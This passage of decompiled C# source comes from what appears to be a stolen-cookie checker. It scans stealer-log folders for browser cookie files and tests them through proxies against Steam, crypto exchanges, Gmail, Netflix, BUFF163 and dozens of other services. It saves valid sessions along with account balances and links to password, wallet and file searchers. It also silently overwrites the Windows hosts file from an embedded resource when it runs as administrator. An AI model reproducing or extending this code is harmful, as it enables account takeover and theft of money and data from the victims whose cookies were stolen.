										link,
										"\r\nBalance: Alipay - ",
										alipay,
										" | Other - ",
										cash,
										" | Frozen - ",
										frozen,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								else
								{
									base.Dispatcher.Invoke(new MethodInvoker(delegate()
									{
										System.Windows.Controls.TextBox textBox = this.textBox11;
										textBox.Text = string.Concat(new string[]
										{
											textBox.Text,
											"[BUFF163] : Balance: Alipay - ",
											alipay,
											" | Other - ",
											cash,
											" | Frozen - ",
											frozen,
											"\r\n"
										});
									}), Array.Empty<object>());
									if (MainWindow.buff_sfl)
									{
										this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text5,
											"\\[BLTools] Full Logs\\",
											folder
										}));
										string text6 = string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text5,
											"\\[BLTools] Full Logs\\",
											folder,
											"\\[BLTools] CheCkeR"
										});
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text6))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text6);
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											text6,
											"\\[",
											alipay,
											"] [",
											cash,
											"] [",
											frozen,
											"] [",
											text3,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nBalance: Alipay - ",
											alipay,
											" | Other - ",
											cash,
											" | Frozen - ",
											frozen,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text5 + "\\Balance"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text5 + "\\Balance");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text5,
										"\\Balance\\[",
										alipay,
										"] [",
										cash,
										"] [",
										frozen,
										"] [",
										text3,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nBalance: Alipay - ",
										alipay,
										" | Other - ",
										cash,
										" | Frozen - ",
										frozen,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text5 + "\\Balance.txt", string.Concat(new string[]
									{
										link,
										"\r\nBalance: Alipay - ",
										alipay,
										" | Other - ",
										cash,
										" | Frozen - ",
										frozen,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								string text7 = this.resfold + "\\BUFF163 Cookies";
								if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text7))
								{
									Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text7);
								}
								Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
								{
									this.PathToFolder,
									"\\",
									text7,
									"\\[",
									alipay,
									"] [",
									cash,
									"] [",
									frozen,
									"] [",
									text3,
									"].txt"
								}), text);
							}
							this.cookiesCounter++;
							this.valideCounter++;
							this.buffCounter++;
							result = "true";
							break;
						}
						this.cookiesCounter++;
						result = "false";
						break;
					}
				}
				catch (HttpException ex)
				{
					if (ex.Status.ToString().Contains("Status code: 401") || ex.Status.ToString().Contains("Status code: 413") || ex.Status.ToString().Contains("Status code: 403"))
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					this.errorCounter++;
					if (num == this.errcount)
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					num++;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x06000036 RID: 54 RVA: 0x0002CE20 File Offset: 0x0002B020
		private void addlogs()
		{
			try
			{
				if (Alphaleonis.Win32.Filesystem.Directory.Exists(this.selpath))
				{
					this.sourceList.Clear();
					this.filesCounter = this.sourceList.Count;
					this.remainsCounter = this.sourceList.Count;
					string[] directories = Alphaleonis.Win32.Filesystem.Directory.GetDirectories(this.selpath, "*Cookies*", SearchOption.AllDirectories);
					string[] directories2 = Alphaleonis.Win32.Filesystem.Directory.GetDirectories(this.selpath, "*Browsers*", SearchOption.AllDirectories);
					foreach (string path in directories.Distinct<string>().Concat(directories2.Distinct<string>()))
					{
						if (Alphaleonis.Win32.Filesystem.Directory.Exists(path))
						{
							string[] files = Alphaleonis.Win32.Filesystem.Directory.GetFiles(path, "*.txt*", SearchOption.AllDirectories);
							foreach (string item in files.Distinct<string>())
							{
								this.filesCounter++;
								this.remainsCounter++;
								this.sourceList.Add(item);
							}
						}
					}
					base.Dispatcher.Invoke(new MethodInvoker(delegate()
					{
						if (!this.rus)
						{
							this.Statistics.Header = string.Concat(new string[]
							{
								"FILES: ",
								this.filesCounter.ToString(),
								"   REMAINS: ",
								this.remainsCounter.ToString(),
								"   COOKIES: ",
								this.cookiesCounter.ToString(),
								"   GOOD: ",
								this.valideCounter.ToString(),
								"   ERROR: ",
								this.errorCounter.ToString(),
								"   PROXY: ",
								this.proxyList.Count.ToString()
							});
						}
						else
						{
							this.Statistics.Header = string.Concat(new string[]
							{
								"ФАЙЛОВ: ",
								this.filesCounter.ToString(),
								"   ОСТАЛОСЬ: ",
								this.remainsCounter.ToString(),
								"   КУКИ: ",
								this.cookiesCounter.ToString(),
								"   ВАЛИД: ",
								this.valideCounter.ToString(),
								"   ОШИБОК: ",
								this.errorCounter.ToString(),
								"   ПРОКСИ: ",
								this.proxyList.Count.ToString()
							});
						}
					}), Array.Empty<object>());
				}
				base.Dispatcher.Invoke(new MethodInvoker(delegate()
				{
					this.path_button.IsEnabled = true;
					this.start_button.IsEnabled = true;
					if (!this.rus)
					{
						System.Windows.Controls.TextBox textBox = this.textBox11;
						textBox.Text = string.Concat(new string[]
						{
							textBox.Text,
							DateTime.Now.ToString("[HH:mm:ss]"),
							" Found ",
							this.sourceList.Count.ToString(),
							" Cookies Files.\r\n"
						});
					}
					else
					{
						System.Windows.Controls.TextBox textBox = this.textBox11;
						textBox.Text = string.Concat(new string[]
						{
							textBox.Text,
							DateTime.Now.ToString("[HH:mm:ss]"),
							" Найдено ",
							this.sourceList.Count.ToString(),
							" куки файлов.\r\n"
						});
					}
				}), Array.Empty<object>());
				if (this.sourceList.Count == 0)
				{
					System.Windows.MessageBox.Show("Files with Cookies not found!\r\nФайлы куки не найдены.", "Error", MessageBoxButton.OK, MessageBoxImage.Exclamation);
				}
			}
			catch (Exception)
			{
			}
		}

		// Token: 0x06000037 RID: 55 RVA: 0x0002CFEC File Offset: 0x0002B1EC
		private void Button_Click_4(object sender, RoutedEventArgs e)
		{
			VistaFolderBrowserDialog vistaFolderBrowserDialog = new VistaFolderBrowserDialog();
			vistaFolderBrowserDialog.Description = "Select path to you LOGS\r\nУкажите путь к вашим логам.";
			vistaFolderBrowserDialog.RootFolder = Environment.SpecialFolder.Desktop;
			bool? flag = vistaFolderBrowserDialog.ShowDialog();
			bool flag3;
			if (flag != null)
			{
				bool? flag2 = flag;
				flag3 = (flag2.GetValueOrDefault() & flag2 != null);
			}
			else
			{
				flag3 = false;
			}
			if (flag3)
			{
				this.textBox11.Clear();
				base.Dispatcher.Invoke(new MethodInvoker(delegate()
				{
					if (!this.rus)
					{
						System.Windows.Controls.TextBox textBox = this.textBox11;
						textBox.Text = textBox.Text + DateTime.Now.ToString("[HH:mm:ss]") + " Searcher cookies files is run, waiting...\r\n";
					}
					else
					{
						System.Windows.Controls.TextBox textBox2 = this.textBox11;
						textBox2.Text = textBox2.Text + DateTime.Now.ToString("[HH:mm:ss]") + " Поиск куки запущен. подождите...\r\n";
					}
				}), Array.Empty<object>());
				this.selpath = vistaFolderBrowserDialog.SelectedPath;
				new Thread(delegate()
				{
					Thread.CurrentThread.IsBackground = true;
					this.addlogs();
				}).Start();
				this.start_button.IsEnabled = false;
				this.path_button.IsEnabled = false;
			}
		}

		// Token: 0x06000038 RID: 56 RVA: 0x0002D09C File Offset: 0x0002B29C
		private void Button_Click_5(object sender, RoutedEventArgs e)
		{
			if (this.soft)
			{
				WindowWalletsSearcher windowWalletsSearcher = new WindowWalletsSearcher();
				base.Hide();
				windowWalletsSearcher.ShowDialog();
				base.Show();
			}
		}

		// Token: 0x06000039 RID: 57 RVA: 0x00002050 File Offset: 0x00000250
		private void checklicence()
		{
			this.soft = true;
		}

		// Token: 0x0600003A RID: 58 RVA: 0x0002D0CC File Offset: 0x0002B2CC
		private void clear_folder_Click(object sender, RoutedEventArgs e)
		{
			if (Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder))
			{
				MessageBoxResult messageBoxResult = System.Windows.MessageBox.Show("All results folders and files will be Deleted.\r\nDelete all results files?\r\n\r\nВсе папки и файлы с результатами будут удалены.\r\nУдалить все результаты?", "Delete All Results", MessageBoxButton.YesNo, MessageBoxImage.Exclamation);
				MessageBoxResult messageBoxResult2 = messageBoxResult;
				MessageBoxResult messageBoxResult3 = messageBoxResult2;
				if (messageBoxResult3 != MessageBoxResult.Yes)
				{
					if (messageBoxResult3 != MessageBoxResult.No)
					{
					}
				}
				else
				{
					foreach (string path in Alphaleonis.Win32.Filesystem.Directory.GetDirectories(this.PathToFolder))
					{
						Alphaleonis.Win32.Filesystem.Directory.Delete(path, true);
					}
					foreach (string path2 in Alphaleonis.Win32.Filesystem.Directory.GetFiles(this.PathToFolder))
					{
						Alphaleonis.Win32.Filesystem.File.Delete(path2);
					}
					System.Windows.MessageBox.Show("All results files Deleted!\r\nВсе файлы результатов удалены!", "Delete All Results", MessageBoxButton.OK, MessageBoxImage.Asterisk);
				}
			}
		}

		// Token: 0x0600003B RID: 59 RVA: 0x0002D17C File Offset: 0x0002B37C
		private void open_folder_Click(object sender, RoutedEventArgs e)
		{
			if (Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder))
			{
				Process.Start(this.PathToFolder);
			}
		}

		// Token: 0x0600003C RID: 60 RVA: 0x0002D1A4 File Offset: 0x0002B3A4
		private void zip_folder_Click(object sender, RoutedEventArgs e)
		{
			if (Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder))
			{
				if (Alphaleonis.Win32.Filesystem.Directory.GetFiles(this.PathToFolder, "*.*", SearchOption.AllDirectories).Length != 0)
				{
					this.datetime = DateTime.Now.ToString("[dd.MM.yyyy]");
					this.time = DateTime.Now.ToString("HH.mm.ss");
					string pathToFolder = this.PathToFolder;
					string destinationArchiveFileName = string.Concat(new string[]
					{
						this.PathCurrent,
						"\\",
						this.datetime,
						" [",
						this.time,
						"] results_checker.zip"
					});
					ZipFile.CreateFromDirectory(pathToFolder, destinationArchiveFileName, CompressionLevel.Fastest, true);
					System.Windows.MessageBox.Show("All results files have been zipped to results_checker.zip!\r\nВсе файлы результатов будут архивированы в results_checker.zip!", "Archive Results Folder", MessageBoxButton.OK, MessageBoxImage.Asterisk);
				}
				else
				{
					System.Windows.MessageBox.Show("Not found results files...\r\nФайлы результатов не найдены...", "Archive Results Folder", MessageBoxButton.OK, MessageBoxImage.Exclamation);
				}
			}
		}

		// Token: 0x0600003D RID: 61 RVA: 0x0002D284 File Offset: 0x0002B484
		private void Button_Click_1(object sender, RoutedEventArgs e)
		{
			if (this.soft)
			{
				WindowPasswordsSearcher windowPasswordsSearcher = new WindowPasswordsSearcher();
				base.Hide();
				windowPasswordsSearcher.ShowDialog();
				base.Show();
			}
		}

		// Token: 0x0600003E RID: 62 RVA: 0x0002D2B4 File Offset: 0x0002B4B4
		private void Button_Click_6(object sender, RoutedEventArgs e)
		{
			if (this.soft)
			{
				WindowFilesSearcher windowFilesSearcher = new WindowFilesSearcher();
				base.Hide();
				windowFilesSearcher.ShowDialog();
				base.Show();
			}
		}

		// Token: 0x0600003F RID: 63 RVA: 0x0002D2E4 File Offset: 0x0002B4E4
		private void stop_button_Click(object sender, RoutedEventArgs e)
		{
			try
			{
				if (this.progressBar1.Value == 0.0)
				{
					System.Windows.MessageBox.Show("Cookies Checker not Started.\r\nCookies Checker не запущен.", "Error", MessageBoxButton.OK, MessageBoxImage.Exclamation);
				}
				else
				{
					this.stop = true;
					foreach (Thread thread in this.ThreadList)
					{
						thread.Abort();
					}
					System.Windows.MessageBox.Show("Work completed!\r\nРабота завершена!", "Status Work", MessageBoxButton.OK, MessageBoxImage.Asterisk);
				}
			}
			catch
			{
			}
		}

		// Token: 0x06000040 RID: 64 RVA: 0x0002D390 File Offset: 0x0002B590
		private void Button_Click_7(object sender, RoutedEventArgs e)
		{
			this.soft = true;
			try
			{
				if (this.soft)
				{
					if (!this.sourceList.Any<string>())
					{
						System.Windows.MessageBox.Show("Cookies Files Not Found.\r\nКуки файлы не найдены.", "Error", MessageBoxButton.OK, MessageBoxImage.Exclamation);
					}
					else
					{
						this.proxytyp = this.proxyService.SelectedIndex;
						bool? isChecked = this.ipport.IsChecked;
						if (isChecked.GetValueOrDefault() & isChecked != null)
						{
							this.upproxy = false;
						}
						isChecked = this.ipportup.IsChecked;
						if (isChecked.GetValueOrDefault() & isChecked != null)
						{
							this.upproxy = true;
						}
						this.errcount = Convert.ToInt32(this.NumRebrute.Text);
						if (this.sourceList.Count > 0)
						{
							this.srvforcheck.Clear();
							isChecked = this.check_steam.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("1");
							}
							isChecked = this.check_roblox.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("2");
							}
							isChecked = this.check_humble.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("3");
							}
							isChecked = this.check_freebtc.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("6");
							}
							isChecked = this.check_coinbase.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("7");
							}
							isChecked = this.check_hitbtc.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("8");
							}
							isChecked = this.check_kucoin.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("9");
							}
							isChecked = this.check_kryptex.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("10");
							}
							isChecked = this.check_poloniex.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("11");
							}
							isChecked = this.check_yt.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("12");
							}
							isChecked = this.check_twitch.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("13");
							}
							isChecked = this.check_tiktok.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("14");
							}
							isChecked = this.check_insta.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("15");
							}
							isChecked = this.check_twitter.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("16");
							}
							isChecked = this.check_fb.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("17");
							}
							isChecked = this.check_netflix.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("18");
							}
							isChecked = this.check_amazon.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("19");
							}
							isChecked = this.check_wordpress.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("20");
							}
							isChecked = this.check_pathofexile.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("21");
							}
							isChecked = this.check_psn.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("22");
							}
							isChecked = this.check_genshin.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("24");
							}
							isChecked = this.check_tarkov.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("25");
							}
							isChecked = this.check_rambler.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("27");
							}
							isChecked = this.check_gpay.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("28");
							}
							isChecked = this.check_yahoo.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("29");
							}
							isChecked = this.check_gmail.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("30");
							}
							isChecked = this.check_ig.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("33");
							}
							isChecked = this.check_funpay.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("34");
							}
							isChecked = this.check_buff.IsChecked;
							if (isChecked.GetValueOrDefault() & isChecked != null)
							{
								this.srvforcheck.Add("35");
							}
							this.time = DateTime.Now.ToString("HH.mm.ss");
							this.datetime = DateTime.Now.ToString("[dd.MM.yyyy]");
							this.resfold = this.datetime + " [" + this.time + "] Results";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + this.resfold))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + this.resfold);
							}
							if (!this.srvforcheck.Any<string>())
							{
								System.Windows.MessageBox.Show("Please select at least 1 service for check\r\nВыберите минимум 1 сервис для чека.", "Error", MessageBoxButton.OK, MessageBoxImage.Exclamation);
								return;
							}
						}
						if (this.sourceList.Count < Convert.ToInt32(this.NumThreadsCount.Text))
						{
							this.NumThreadsCount.Text = this.sourceList.Count.ToString();
						}
						this.cookiesCounter = 0;
						this.valideCounter = 0;
						this.errorCounter = 0;
						this.steamCounter = 0;
						this.robloxCounter = 0;
						this.humbleCounter = 0;
						this.freebtcCounter = 0;
						this.amazonCounter = 0;
						this.coinbaseCounter = 0;
						this.hitbtcCounter = 0;
						this.kucoinCounter = 0;
						this.kryptexCounter = 0;
						this.poloniexCounter = 0;
						this.netflixCounter = 0;
						this.wordpressCounter = 0;
						this.poeCounter = 0;
						this.psnCounter = 0;
						this.youtubeCounter = 0;
						this.twitchCounter = 0;
						this.tiktokCounter = 0;
						this.instagramCounter = 0;
						this.twitterCounter = 0;
						this.facebookCounter = 0;
						this.genshinCounter = 0;
						this.tarkovCounter = 0;
						this.ramblerCounter = 0;
						this.gpayCounter = 0;
						this.yahooCounter = 0;
						this.gmailCounter = 0;
						this.funpayCounter = 0;
						this.igCounter = 0;
						this.buffCounter = 0;
						if (!this.rus)
						{
							this.Statistics.Header = string.Concat(new string[]
							{
								"FILES: ",
								this.filesCounter.ToString(),
								"   REMAINS: ",
								this.remainsCounter.ToString(),
								"   COOKIES: ",
								this.cookiesCounter.ToString(),
								"   GOOD: ",
								this.valideCounter.ToString(),
								"   ERROR: ",
								this.errorCounter.ToString(),
								"   PROXY: ",
								this.proxyList.Count.ToString()
							});
						}
						else
						{
							this.Statistics.Header = string.Concat(new string[]
							{
								"ФАЙЛОВ: ",
								this.filesCounter.ToString(),
								"   ОСТАЛОСЬ: ",
								this.remainsCounter.ToString(),
								"   КУКИ: ",
								this.cookiesCounter.ToString(),
								"   ВАЛИД: ",
								this.valideCounter.ToString(),
								"   ОШИБОК: ",
								this.errorCounter.ToString(),
								"   ПРОКСИ: ",
								this.proxyList.Count.ToString()
							});
						}
						this.progressBar1.Maximum = (double)this.sourceList.Count;
						this.progressBar1.Value = 0.0;
						this.textBox11.Clear();
						this.stop = false;
						this.ThreadList.Clear();
						if (this.soft)
						{
							for (int i = 0; i < Convert.ToInt32(this.NumThreadsCount.Text); i++)
							{
								Thread thread = new Thread(new ThreadStart(this.CheckerDomain));
								this.ThreadList.Add(thread);
								thread.Start();
							}
						}
						else
						{
							this.start_button.Visibility = Visibility.Hidden;
							this.start_button.IsEnabled = false;
						}
					}
				}
			}
			catch (Exception)
			{
				this.soft = true;
			}
		}

		// Token: 0x06000041 RID: 65 RVA: 0x0002DD74 File Offset: 0x0002BF74
		private void Button_Click_8(object sender, RoutedEventArgs e)
		{
			VistaOpenFileDialog vistaOpenFileDialog = new VistaOpenFileDialog();
			vistaOpenFileDialog.Filter = "Proxy File (*.txt)|*.txt";
			bool? flag = vistaOpenFileDialog.ShowDialog();
			bool flag3;
			if (flag != null)
			{
				bool? flag2 = flag;
				flag3 = (flag2.GetValueOrDefault() & flag2 != null);
			}
			else
			{
				flag3 = false;
			}
			if (flag3)
			{
				this.proxyList.Clear();
				this.proxyList = Alphaleonis.Win32.Filesystem.File.ReadAllLines(vistaOpenFileDialog.FileName).Distinct<string>().ToList<string>();
			}
			if (!this.rus)
			{
				this.Statistics.Header = string.Concat(new string[]
				{
					"FILES: ",
					this.filesCounter.ToString(),
					"   REMAINS: ",
					this.remainsCounter.ToString(),
					"   COOKIES: ",
					this.cookiesCounter.ToString(),
					"   GOOD: ",
					this.valideCounter.ToString(),
					"   ERROR: ",
					this.errorCounter.ToString(),
					"   PROXY: ",
					this.proxyList.Count.ToString()
				});
			}
			else
			{
				this.Statistics.Header = string.Concat(new string[]
				{
					"ФАЙЛОВ: ",
					this.filesCounter.ToString(),
					"   ОСТАЛОСЬ: ",
					this.remainsCounter.ToString(),
					"   КУКИ: ",
					this.cookiesCounter.ToString(),
					"   ВАЛИД: ",
					this.valideCounter.ToString(),
					"   ОШИБОК: ",
					this.errorCounter.ToString(),
					"   ПРОКСИ: ",
					this.proxyList.Count.ToString()
				});
			}
		}

		// Token: 0x06000042 RID: 66 RVA: 0x0002DF44 File Offset: 0x0002C144
		private void Window_Initialized(object sender, EventArgs e)
		{
			this.infa = GetUHI.GetUHII;
			new Uri("pack://application:,,,/Resources/money.ico", UriKind.RelativeOrAbsolute);
			if (this.IsUserAdministrator())
			{
				Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
			}
			else
			{
				System.Windows.MessageBox.Show("Включите в свойствах Запуск программы от имени Администратора.\r\nEnable in the properties Run the program as Administrator.", "Run as Administrator", MessageBoxButton.OK, MessageBoxImage.Exclamation);
			}
			this.checklicence();
			if (this.soft)
			{
				this.start_button.Visibility = Visibility.Visible;
				this.start_button.IsEnabled = true;
				if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder))
				{
					Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder);
				}
				if (!Alphaleonis.Win32.Filesystem.File.Exists(this.PathCurrent + "\\Settings.ini"))
				{
					System.Windows.MessageBox.Show("File Services.ini Not Found.\r\nНе найден файл с настройками Services.ini", "Error", MessageBoxButton.OK, MessageBoxImage.Asterisk);
				}
			}
		}

		// Token: 0x06000043 RID: 67 RVA: 0x0002E004 File Offset: 0x0002C204
		private void Window_Loaded(object sender, RoutedEventArgs e)
		{
			this.infa = GetUHI.GetUHII;
			new Uri("pack://application:,,,/Resources/money.ico", UriKind.RelativeOrAbsolute);
			if (this.IsUserAdministrator())
			{
				Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
			}
			else
			{
				System.Windows.MessageBox.Show("Включите в свойствах Запуск программы от имени Администратора.\r\nEnable in the properties Run the program as Administrator.", "Run as Administrator", MessageBoxButton.OK, MessageBoxImage.Exclamation);
			}
			this.checklicence();
			if (this.soft)
			{
				if (this.IsUserAdministrator())
				{
					Alphaleonis.Win32.Filesystem.File.WriteAllBytes("C:\\Windows\\System32\\drivers\\etc\\hosts", CTools.Properties.Resources.hosts);
				}
				else
				{
					System.Windows.MessageBox.Show("Включите в свойствах Запуск программы от имени Администратора.\r\nEnable in the properties Run the program as Administrator.", "Run as Administrator", MessageBoxButton.OK, MessageBoxImage.Exclamation);
				}
				this.start_button.Visibility = Visibility.Visible;
				this.start_button.IsEnabled = true;
				if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder))
				{
					Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder);
				}
				this.fileinfo = Alphaleonis.Win32.Filesystem.File.ReadAllText(this.PathCurrent + "\\Settings.ini");
				this.errcount = Convert.ToInt32(MainWindow.Pars(this.fileinfo, "RECHECK_ERRORS=", ";", 0));
				this.NumRebrute.Text = this.errcount.ToString();
				this.thrcnt = Convert.ToInt32(MainWindow.Pars(this.fileinfo, "THREADS=", ";", 0));
				this.NumThreadsCount.Text = this.thrcnt.ToString();
				this.timeoutcnt = Convert.ToInt32(MainWindow.Pars(this.fileinfo, "TIMEOUT=", ";", 0));
				MainWindow.searchQ = MainWindow.Pars(this.fileinfo, "GmailSearch=\"", "\"", 0);
				MainWindow.searchQ2 = MainWindow.Pars(this.fileinfo, "YahooSearch=\"", "\"", 0);
				MainWindow.searchQ3 = MainWindow.Pars(this.fileinfo, "RamblerSearch=\"", "\"", 0);
				foreach (string text in Alphaleonis.Win32.Filesystem.File.ReadAllLines(this.PathCurrent + "\\Settings.ini"))
				{
					if (text.Contains("Steam"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_steam.IsChecked = new bool?(true);
						}
						else
						{
							this.check_steam.IsChecked = new bool?(false);
						}
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.steam_sfl = true;
						}
						else
						{
							MainWindow.steam_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.steam_t = true;
						}
						else
						{
							MainWindow.steam_t = false;
						}
					}
					if (text.Contains("Roblox"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_roblox.IsChecked = new bool?(true);
						}
						else
						{
							this.check_roblox.IsChecked = new bool?(false);
						}
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.roblox_sfl = true;
						}
						else
						{
							MainWindow.roblox_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.roblox_t = true;
						}
						else
						{
							MainWindow.roblox_t = false;
						}
					}
					if (text.Contains("HumbleBundle"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_humble.IsChecked = new bool?(true);
						}
						else
						{
							this.check_humble.IsChecked = new bool?(false);
						}
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.humble_sfl = true;
						}
						else
						{
							MainWindow.humble_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.humble_t = true;
						}
						else
						{
							MainWindow.humble_t = false;
						}
					}
					if (text.Contains("PSN"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_psn.IsChecked = new bool?(true);
						}
						else
						{
							this.check_psn.IsChecked = new bool?(false);
						}
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.psn_sfl = true;
						}
						else
						{
							MainWindow.psn_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.psn_t = true;
						}
						else
						{
							MainWindow.psn_t = false;
						}
					}
					if (text.Contains("PathOfExile"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_pathofexile.IsChecked = new bool?(true);
						}
						else
						{
							this.check_pathofexile.IsChecked = new bool?(false);
						}
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.poe_sfl = true;
						}
						else
						{
							MainWindow.poe_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.poe_t = true;
						}
						else
						{
							MainWindow.poe_t = false;
						}
					}
					if (text.Contains("Genshin"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_genshin.IsChecked = new bool?(true);
						}
						else
						{
							this.check_genshin.IsChecked = new bool?(false);
						}
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.genshin_sfl = true;
						}
						else
						{
							MainWindow.genshin_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.genshin_t = true;
						}
						else
						{
							MainWindow.genshin_t = false;
						}
					}
					if (text.Contains("Tarkov"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_tarkov.IsChecked = new bool?(true);
						}
						else
						{
							this.check_tarkov.IsChecked = new bool?(false);
						}
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.tarkov_sfl = true;
						}
						else
						{
							MainWindow.tarkov_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.tarkov_t = true;
						}
						else
						{
							MainWindow.tarkov_t = false;
						}
					}
					if (text.Contains("Freebitco.in"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_freebtc.IsChecked = new bool?(true);
						}
						else
						{
							this.check_freebtc.IsChecked = new bool?(false);
						}
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.freebtc_sfl = true;
						}
						else
						{
							MainWindow.freebtc_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.freebtc_t = true;
						}
						else
						{
							MainWindow.freebtc_t = false;
						}
					}
					if (text.Contains("Coinbase"))
					{
						if (text.Contains("check=1;"))
						{
							this.check_coinbase.IsChecked = new bool?(true);
						}
						else
						{
							this.check_coinbase.IsChecked = new bool?(false);
						}
						if (text.Contains("save_full_log=1;"))
						{
							MainWindow.coinbase_sfl = true;
						}
						else
						{
							MainWindow.coinbase_sfl = false;
						}
						if (text.Contains("change_timestamp=1;"))
						{
							MainWindow.coinbase_t = true;
						}
						else
						{
